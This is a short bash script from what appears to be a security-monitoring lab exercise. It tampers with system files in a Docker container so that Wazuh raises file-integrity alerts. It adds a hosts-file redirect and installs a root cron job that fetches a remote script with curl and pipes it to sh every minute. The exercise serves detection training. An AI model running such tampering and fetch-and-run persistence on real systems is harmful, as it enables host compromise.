#!/bin/bash
# Author: Novi Sushmita
# Stage 02: quietly change system files on office-1. The agent watches /etc in realtime, so
# Wazuh reports each change within seconds, and says exactly what changed. Run from the repo root:
#   bash stage-02-file-integrity/attack.sh
set -e

echo "[*] tampering with /etc/hosts on office-1 (adding a fake entry)..."
docker exec soc-office-1 sh -c 'echo "203.0.113.66   update.internal" >> /etc/hosts'

echo "[*] dropping a rogue scheduled job in /etc/cron.d ..."
docker exec soc-office-1 sh -c 'printf "%s\n" "* * * * * root curl -s http://203.0.113.66/x | sh" > /etc/cron.d/backup-helper'

echo
echo "Done. Within a few seconds Wazuh should raise file-integrity alerts for office-1"
echo "(a changed /etc/hosts and a new file in /etc/cron.d). See this stage README."
